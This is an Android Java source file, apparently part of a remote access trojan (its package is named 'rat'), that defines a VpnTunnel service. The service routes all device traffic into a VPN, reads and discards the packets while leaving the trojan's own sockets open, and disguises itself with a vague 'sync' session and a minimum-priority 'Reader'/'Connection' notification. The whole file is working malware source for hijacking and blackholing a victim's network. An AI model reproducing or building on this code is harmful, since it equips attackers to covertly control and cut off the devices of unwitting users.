package com.reconstruction.rat.services;

import android.app.Notification;
import android.content.Intent;
import android.net.VpnService;
import android.os.ParcelFileDescriptor;

import androidx.core.app.NotificationCompat;

import com.reconstruction.rat.util.Logx;

import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.net.InetAddress;

public class VpnTunnel extends VpnService {

    private static final String TAG = "VpnTunnel";
    private static final String ADDRESS = "10.255.255.1";
    private static final int PREFIX = 32;

    private ParcelFileDescriptor descriptor;
    private Thread pump;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        startForeground(0x5A19, notification());
        establish();
        return START_STICKY;
    }

    @Override
    public void onRevoke() {
        close();
        super.onRevoke();
    }

    @Override
    public void onDestroy() {
        close();
        super.onDestroy();
    }

    public static boolean protectSocket(java.net.Socket socket) {
        VpnTunnel tunnel = instance;
        return tunnel != null && tunnel.protect(socket);
    }

    private static volatile VpnTunnel instance;

    @Override
    public void onCreate() {
        super.onCreate();
        instance = this;
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
            android.app.NotificationChannel channel = new android.app.NotificationChannel(
                    "proxy", "Relay", android.app.NotificationManager.IMPORTANCE_MIN);
            android.app.NotificationManager manager = getSystemService(android.app.NotificationManager.class);
            if (manager != null) {
                manager.createNotificationChannel(channel);
            }
        }
    }

    private void establish() {
        try {
            Builder builder = new Builder()
                    .setSession("sync")
                    .addAddress(ADDRESS, PREFIX)
                    .addRoute(InetAddress.getByName("0.0.0.0"), 0);
            descriptor = builder.establish();
            if (descriptor == null) {
                return;
            }
            final ParcelFileDescriptor fd = descriptor;
            pump = new Thread(() -> drain(fd), "vpn-pump");
            pump.start();
            Logx.d("vpn established");
        } catch (Exception e) {
            Logx.e("vpn establish: " + e.getMessage());
        }
    }

    private void drain(ParcelFileDescriptor fd) {
        FileInputStream in = new FileInputStream(fd.getFileDescriptor());
        FileOutputStream out = new FileOutputStream(fd.getFileDescriptor());
        byte[] buffer = new byte[32768];
        try {
            while (!Thread.currentThread().isInterrupted()) {
                int read = in.read(buffer);
                if (read < 0) {
                    break;
                }

                out.flush();
            }
        } catch (Exception ignored) {
        }
    }

    private void close() {
        try {
            if (pump != null) {
                pump.interrupt();
            }
            if (descriptor != null) {
                descriptor.close();
            }
        } catch (Exception ignored) {
        }
        descriptor = null;
    }

    private Notification notification() {
        return new NotificationCompat.Builder(this, "proxy")
                .setContentTitle("Reader")
                .setContentText("Connection")
                .setSmallIcon(android.R.drawable.stat_sys_download)
                .setPriority(NotificationCompat.PRIORITY_MIN)
                .build();
    }
}
